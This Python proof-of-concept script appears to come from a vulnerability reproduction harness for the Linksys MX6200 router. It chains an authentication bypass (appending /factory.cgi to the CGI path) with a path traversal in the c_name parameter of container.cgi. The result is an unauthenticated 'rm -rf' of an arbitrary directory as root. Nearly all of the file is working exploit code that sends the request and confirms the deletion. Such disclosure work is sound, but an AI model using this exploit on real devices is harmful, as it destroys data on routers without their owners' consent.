#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-container-cgi-traversal - /cgi-bin/container.cgi c_name path traversal
(Linksys MX6200 1.0.14.216738) -> root `rm -rf` of an arbitrary directory.

container.cgi does (CONTAINER_DIR=/var/config/container1):

    NAME=$(get_cgi_val "c_name")          # QUERY_STRING, %2F decoded, not sanitised
    if [ -d "${CONTAINER_DIR}/${NAME}" ]; then
        ...
        rm -rf ${CONTAINER_DIR}/${NAME}

With c_name=../../../../www/ui/local/dynamic the guard passes and `rm -rf
/var/config/container1/../../../../www/ui/local/dynamic` deletes
/www/ui/local/dynamic as root.  (Four `..` because /var -> /tmp/var on this
rootfs: /var/config/container1/../../../ resolves to /tmp, not /.)

The script relies only on lighttpd basic auth, which VULN-lt-auth-bypass
removes: appending /factory.cgi skips auth.  This PoC therefore deletes the
directory with NO credentials at all (the remove branch sleeps ~6s).
"""
import argparse
import sys

from _common import Checks, finish, http_request, jnap, nonce, parse_target

TARGET_DIR = "../../../../www/ui/local/dynamic"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="https://host:port (443 port)")
    ap.add_argument("--http-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "https")
    if scheme != "https":
        sys.stderr.write("this PoC needs the HTTPS port\n")
        return 2
    http_port = args.http_port or (port - 1)
    print(f"target={args.target} host={host} https={port} http={http_port} nonce={nonce()}")

    checks = Checks()

    # plaintext nonce carrier
    st, j, _ = jnap(host, http_port, "core/GetDeviceInfo", {})
    checks.add("HTTP nonce carrier: unauth core/GetDeviceInfo over plain HTTP",
               st == 200 and (j or {}).get("result") == "OK",
               f"HTTP {st} result={(j or {}).get('result')}")

    # before: directory and file exist
    st0, _ = http_request(f"https://{host}:{port}/ui/local/dynamic/index.html")
    checks.add("before: /ui/local/dynamic/index.html -> 200",
               st0 == 200, f"HTTP {st0}")

    # control: direct container.cgi without credentials is rejected
    st1, _ = http_request(
        f"https://{host}:{port}/cgi-bin/container.cgi?CMD=remove&c_name={TARGET_DIR}")
    checks.add("control: direct /cgi-bin/container.cgi without credentials -> 401",
               st1 == 401, f"HTTP {st1}")

    # trigger: auth bypass + path traversal -> rm -rf
    st2, b2 = http_request(
        f"https://{host}:{port}/cgi-bin/container.cgi/factory.cgi"
        f"?CMD=remove&c_name={TARGET_DIR}", timeout=60)
    checks.add("trigger: unauth container.cgi/factory.cgi CMD=remove removes /www/ui/local/dynamic",
               st2 == 200 and "removing container" in b2,
               f"HTTP {st2} body[:140]={b2[:140]!r}")

    # after: index.html is gone
    st3, _ = http_request(f"https://{host}:{port}/ui/local/dynamic/index.html")
    checks.add("after: /ui/local/dynamic/index.html -> 404 (directory deleted)",
               st3 == 404, f"HTTP {st3}")

    # server still alive and other static files remain
    st4, _ = http_request(f"https://{host}:{port}/ui/local/static/favicon.ico")
    checks.add("server alive: /ui/local/static/favicon.ico -> 200",
               st4 == 200, f"HTTP {st4}")

    if checks.all_ok:
        finish("PASS",
               "unauthenticated GET /cgi-bin/container.cgi/factory.cgi?CMD=remove"
               "&c_name=../../../../www/ui/local/dynamic returned 'removing container' "
               "and /www/ui/local/dynamic disappeared (index.html 200 -> 404) as root")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
